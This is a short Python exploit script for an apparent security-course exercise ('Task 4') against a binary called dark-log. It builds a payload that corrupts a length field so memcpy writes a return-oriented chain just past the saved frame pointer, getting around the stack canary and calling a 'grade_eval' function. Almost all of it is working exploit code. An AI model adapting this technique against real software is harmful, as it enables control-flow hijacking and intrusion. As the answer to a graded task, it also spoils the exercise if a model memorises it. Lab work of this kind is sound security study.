#!/usr/bin/env python3
"""Task 4: bypass the canary in dark-log by redirecting memcpy's destination."""
import sys, struct

p64 = lambda x: struct.pack('<Q', x)

chain  = p64(0x4018a3)   # pop rdi ; ret
chain += p64(0x4)        # rdi = 4
chain += p64(0x4018a4)   # ret (align)
chain += p64(0x401677)   # grade_eval
chain  = chain.ljust(128, b'A')   # first 128 bytes = memcpy source

payload  = chain                    # [0..127]   -> copied to rbp+8
payload += b'B' * 128               # [128..255] filler up to len
payload += struct.pack('<I', 168)   # [256..259] len = 0xa8 -> logMsg+168 = rbp+8

sys.stdout.buffer.write(payload)
